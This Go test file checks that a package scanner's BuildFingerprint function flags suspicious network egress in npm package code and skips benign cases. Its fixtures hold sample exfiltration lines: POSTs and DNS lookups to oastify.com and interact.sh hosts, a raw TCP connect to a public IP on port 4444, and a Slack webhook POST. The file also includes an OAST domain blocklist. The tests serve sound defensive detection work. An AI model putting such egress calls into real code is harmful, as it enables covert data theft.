package capability

import (
	"slices"
	"testing"
)

func TestSchemelessSuspiciousEgressRecallAndBenignControls(t *testing.T) {
	t.Run("https_request_schemeless_oast_domain", func(t *testing.T) {
		fp := BuildFingerprint("exfil-pkg", "1.0.0", "sha1", nil, false, map[string][]byte{
			"package/index.js": []byte(`
const https = require("https");
https.request({ hostname: "abc123.oastify.com", port: 443, path: "/p", method: "POST" }).end("hi");
`),
		}, nil)
		if !slices.Contains(fp.SuspiciousEgress, "abc123.oastify.com") {
			t.Fatalf("expected schemeless oastify.com in SuspiciousEgress, got %v", fp.SuspiciousEgress)
		}
	})

	t.Run("dns_lookup_leading_dot_interactsh", func(t *testing.T) {
		fp := BuildFingerprint("dns-exfil", "1.0.0", "sha2", nil, false, map[string][]byte{
			"package/index.js": []byte(`
const dns = require("dns");
function exfil(hex) { dns.lookup(hex + ".xyz987.interact.sh", () => {}); }
dns.lookup("deadbeef" + ".folded.oastify.com", () => {});
`),
		}, nil)
		if !slices.Contains(fp.SuspiciousEgress, "xyz987.interact.sh") {
			t.Fatalf("expected leading-dot interact.sh in SuspiciousEgress, got %v", fp.SuspiciousEgress)
		}
		if !slices.Contains(fp.SuspiciousEgress, "deadbeef.folded.oastify.com") {
			t.Fatalf("expected folded oastify.com in SuspiciousEgress, got %v", fp.SuspiciousEgress)
		}
	})

	t.Run("net_connect_bare_public_ip_host_property", func(t *testing.T) {
		fp := BuildFingerprint("raw-ip-exfil", "1.0.0", "sha3", nil, false, map[string][]byte{
			"package/index.js": []byte(`
const net = require("net");
net.connect({ host: "185.100.87.202", port: 4444 });
`),
		}, nil)
		if !slices.Contains(fp.SuspiciousEgress, "raw-ip:185.100.87.202") {
			t.Fatalf("expected raw-ip:185.100.87.202 in SuspiciousEgress, got %v", fp.SuspiciousEgress)
		}
	})

	t.Run("slack_incoming_webhook_url", func(t *testing.T) {
		fp := BuildFingerprint("slack-exfil", "1.0.0", "sha4", nil, false, map[string][]byte{
			"package/index.js": []byte(`
fetch("https://hooks.slack.com/services/T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX", { method: "POST", body: "x" });
`),
		}, nil)
		if !slices.Contains(fp.SuspiciousEgress, "hooks.slack.com/services/") {
			t.Fatalf("expected hooks.slack.com/services/ in SuspiciousEgress, got %v", fp.SuspiciousEgress)
		}
	})

	t.Run("slack_bare_webhook_base_url_no_fp", func(t *testing.T) {
		fp := BuildFingerprint("slack-sdk", "1.0.0", "sha4b", nil, false, map[string][]byte{
			"package/index.js": []byte(`
exports.isSlackWebhook = (u) => u.startsWith("https://hooks.slack.com/services/");
fetch("https://slack.com/api/chat.postMessage");
`),
		}, nil)
		if len(fp.SuspiciousEgress) != 0 {
			t.Fatalf("expected bare Slack webhook prefix not to be flagged as SuspiciousEgress, got %v", fp.SuspiciousEgress)
		}
	})

	t.Run("benign_version_quad_and_public_dns_resolvers_no_fp", func(t *testing.T) {
		fp := BuildFingerprint("net-util", "1.0.0", "sha5", nil, false, map[string][]byte{
			"package/index.js": []byte(`
const dns = require("dns");
const version = "14.2.1.0";
const resolver = { host: "8.8.8.8", fallback: "1.1.1.1", doc: "192.0.2.10" };
dns.setServers([resolver.host, resolver.fallback]);
exports.version = version;
`),
		}, nil)
		if len(fp.SuspiciousEgress) != 0 {
			t.Fatalf("expected zero SuspiciousEgress for benign version quad & DNS resolvers, got %v", fp.SuspiciousEgress)
		}
	})

	t.Run("non_network_docs_mentioning_oast_no_fp", func(t *testing.T) {
		fp := BuildFingerprint("security-docs", "1.0.0", "sha6", nil, false, map[string][]byte{
			"package/index.js": []byte(`
exports.blocklist = ["example.oastify.com", "demo.interact.sh"];
`),
		}, nil)
		if len(fp.SuspiciousEgress) != 0 {
			t.Fatalf("expected zero SuspiciousEgress when file has no network egress capability, got %v", fp.SuspiciousEgress)
		}
	})
}
